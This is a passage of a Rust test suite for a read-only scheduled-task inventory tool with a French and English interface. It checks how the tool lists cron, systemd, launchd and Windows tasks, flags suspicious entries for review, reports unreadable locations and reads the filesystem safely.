    let states: Vec<&str> = (0..3).map(|i| cell(&output, i, "État")).collect();
    assert_eq!(states, vec!["Actif", "Désactivé", "Inconnu"]);
}

#[test]
fn nothing_found_is_said_plainly() {
    let output = run_tool(FakeHost::new(Os::Linux), defaults());
    assert!(output.selection.as_ref().unwrap().rows.is_empty());
    assert_eq!(summary(&output, "Sources lues"), vec!["aucune"]);
    assert_eq!(summary(&output, "Tâches trouvées"), vec!["0"]);
    assert!(summary(&output, "État").is_empty());
    assert_eq!(summary(&output, "À examiner"), vec!["aucune"]);
    assert!(output.text.starts_with("Aucune tâche planifiée trouvée dans les sources lues."));
    assert!(!output.text.contains("ne prouve rien"));
}

#[test]
fn unreadable_places_are_listed_in_the_summary() {
    let host = linux().file("/etc/crontab", "0 1 * * * root /bin/true\n").deny("/etc/cron.d").deny("/var/spool/cron/crontabs");
    let output = run_tool(host, defaults());
    assert_eq!(summary(&output, "Non lu"), vec!["/etc/cron.d — droits insuffisants", "/var/spool/cron/crontabs — droits insuffisants"]);
}

#[test]
fn the_closing_note_depends_on_the_system() {
    let note = |os: Os| run_tool(FakeHost::new(os).file("/etc/crontab", "0 1 * * * root /bin/true\n"), defaults()).text;
    assert!(note(Os::Linux).contains("« at » et anacron ne sont pas lues"));
    assert!(note(Os::Mac).contains("tâches de launchd sont lues mais pas modifiées ici"));
    assert!(note(Os::Windows).contains("« Non lu »"));
    assert!(run_tool(FakeHost::new(Os::Linux), defaults()).text.ends_with("Rien n'est modifié tant que vous ne cliquez pas sur un bouton du tableau."));
}

#[test]
fn the_output_is_in_english_when_asked() {
    with_lang(Lang::En, || {
        let output = run_tool(mixed(), defaults());
        assert_eq!(output.selection.as_ref().unwrap().columns, vec!["Source", "Name", "When", "Command", "Account", "State", "Remarks"]);
        assert_eq!(summary(&output, "Tasks found"), vec!["6"]);
        assert_eq!(summary(&output, "To examine"), vec!["3"]);
        assert_eq!(summary(&output, "State"), vec!["6 enabled, 0 disabled, 0 of unknown state"]);
        assert_eq!(summary(&output, "Sources read"), vec!["Windows Task Scheduler, cron"]);
        assert!(cell(&output, 0, "Remarks").starts_with("To examine: runs a base64-encoded command"));
        assert_eq!(cell(&output, 4, "When"), "every day at 03:00 (0 3 * * *)");
        assert_eq!(cell(&output, 4, "State"), "Enabled");
        assert!(output.text.contains("“To examine” proves nothing"));
    });
}

#[test]
fn notes_follow_the_flags_in_the_remarks_column() {
    let mut host = linux().file("/etc/crontab", "0 1 * * * root /tmp/gone.sh\n");
    host.existing = Some(Default::default());
    let output = run_tool(host, defaults());
    assert_eq!(cell(&output, 0, "Remarques"), "À examiner : lance un programme situé dans un dossier temporaire ou partagé : /tmp/gone.sh · programme introuvable : /tmp/gone.sh");
}

#[test]
fn the_tool_is_registered_and_watchable() {
    let tool = ScheduledTasks { host: Box::new(linux()) };
    let info = tool.info();
    assert_eq!((info.id.as_str(), info.category.as_str(), info.order), ("scheduled_tasks", "Système", 30));
    assert!(info.watchable && !info.live);
    let fields = tool.fields();
    assert_eq!(fields.iter().map(|f| f.id.as_str()).collect::<Vec<_>>(), vec!["hide_builtin", "only_flagged", "search", "show_deleted"]);
    assert!(!fields.iter().any(|f| matches!(f.kind, multitool_core::FieldKind::Secret)));
    let default = |id: &str| fields.iter().find(|f| f.id == id).and_then(|f| f.default.clone());
    assert_eq!(default("hide_builtin"), Some(serde_json::json!(true)), "les tâches intégrées sont masquées par défaut");
    assert_eq!(default("only_flagged"), Some(serde_json::json!(false)));
    for reserved in ["format", "quiet", "lang"] {
        assert!(!fields.iter().any(|f| f.id == reserved));
    }
    assert!(!tool.info().description.is_empty());
}

#[test]
fn the_output_is_identical_from_one_run_to_the_next() {
    let first = run_tool(mixed(), defaults());
    let second = run_tool(mixed(), defaults());
    assert_eq!(first, second);
}

#[test]
fn progress_is_reported_once() {
    let tool = ScheduledTasks { host: Box::new(linux()) };
    let count = std::cell::Cell::new(0);
    tool.run_with_progress(&defaults(), &|_| count.set(count.get() + 1)).unwrap();
    assert_eq!(count.get(), 1);
}

#[test]
fn collect_gathers_all_sources() {
    let inventory = collect(&mixed());
    assert_eq!(inventory.tasks.len(), 6);
    assert_eq!(inventory.read.iter().copied().collect::<Vec<_>>(), vec![Source::Windows, Source::Cron]);
}

// ---------------------------------------------------------------- accès au système

#[test]
fn the_fixture_folder_stands_in_for_the_system() {
    let dir = Dir::new("fixture");
    dir.put("etc/crontab", "0 3 * * * root /usr/local/bin/backup\n");
    dir.put("home/demo/.config/systemd/user/sync.timer", "[Timer]\nOnBootSec=1min\n");
    dir.put("home/demo/.config/systemd/user/sync.service", "[Service]\nExecStart=/usr/bin/sync\n");
    dir.put("commands/powershell", DUMP_OK);
    let host = FsHost::fixture(dir.path().to_path_buf());
    assert_eq!(host.user().as_deref(), Some("demo"));
    assert_eq!(host.home().as_deref(), Some("/home/demo"));
    assert_eq!(host.exists("/etc/crontab"), None, "dans un faux système, on ne sait pas si un programme existe");
    assert!(host.run("systemctl", &[]).is_none());
    let output = ScheduledTasks { host: Box::new(host) }.run(&defaults()).unwrap();
    assert_eq!(names(&output), vec![r"\Test\Notepad", "/etc/crontab:1", "sync.timer"]);
    assert_eq!(cell(&output, 2, "Source"), "minuterie systemd (utilisateur)");
    assert_eq!(cell(&output, 2, "Compte"), "demo");
}

#[test]
fn the_real_host_reads_lists_and_measures() {
    let dir = Dir::new("real");
    dir.put("b.txt", "bonjour\n");
    dir.put("a.txt", "x");
    let host = FsHost::real();
    let path = |name: &str| dir.path().join(name).to_string_lossy().into_owned();
    assert_eq!(host.read(&path("b.txt")).as_deref(), Some("bonjour\n"));
    assert_eq!(host.read(&path("absent")), None);
    assert_eq!(host.read(&dir.path().to_string_lossy()), None, "un dossier n'est pas un fichier");
    assert_eq!(host.list(&dir.path().to_string_lossy()), Listing::Names(vec!["a.txt".into(), "b.txt".into()]));
    assert_eq!(host.list(&path("absent")), Listing::Missing);
    assert_eq!(host.list(&path("a.txt")), Listing::Missing, "un fichier n'est pas un dossier");
    assert_eq!(host.exists(&path("a.txt")), Some(true));
    assert_eq!(host.exists(&path("absent")), Some(false));
    // Un chemin n'a de sens que pour le système qui l'écrit : l'autre ne peut pas dire s'il existe.
    if cfg!(windows) {
        assert_eq!(host.exists("C:\\Windows\\x.exe"), Some(false), "ce fichier n'existe pas");
        assert_eq!(host.exists("/etc/crontab"), None, "un chemin Unix n'a pas de sens ici");
    } else {
        assert_eq!(host.exists("C:\\Windows\\x.exe"), None, "un chemin Windows n'a pas de sens ici");
    }
    assert_eq!(host.os() == Os::Windows, cfg!(windows));
}

#[test]
fn reading_is_capped_at_one_mebibyte() {
    let dir = Dir::new("cap");
    let path = dir.put("big", &"a".repeat(3 * 1024 * 1024));
    assert_eq!(FsHost::real().read(&path.to_string_lossy()).unwrap().len(), 1024 * 1024);
}

#[cfg(unix)]
#[test]
fn the_real_host_knows_executables_runs_commands_and_denial() {
    use std::os::unix::fs::PermissionsExt;
    let dir = Dir::new("unix");
    let script = dir.put("run.sh", "#!/bin/sh\n");
    let plain = dir.put("plain.txt", "x");
    fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
    fs::set_permissions(&plain, fs::Permissions::from_mode(0o644)).unwrap();
    let host = FsHost::real();
    assert_eq!(host.is_executable(&script.to_string_lossy()), Some(true));
    assert_eq!(host.is_executable(&plain.to_string_lossy()), Some(false));
    assert_eq!(host.is_executable(&dir.path().join("absent").to_string_lossy()), None);
    assert_eq!(host.run("echo", &["bonjour"]).as_deref(), Some("bonjour\n"));
    assert_eq!(host.run("false", &[]), None, "une commande qui échoue ne donne rien");
    assert_eq!(host.run("une-commande-qui-n-existe-pas", &[]), None);
    let locked = dir.path().join("locked");
    fs::create_dir(&locked).unwrap();
    fs::set_permissions(&locked, fs::Permissions::from_mode(0o000)).unwrap();
    // Le super-utilisateur lit tout : le refus ne se constate que pour un compte ordinaire.
    let listing = host.list(&locked.to_string_lossy());
    assert!(listing == Listing::Denied || listing == Listing::Names(Vec::new()), "{listing:?}");
    fs::set_permissions(&locked, fs::Permissions::from_mode(0o755)).unwrap();
}
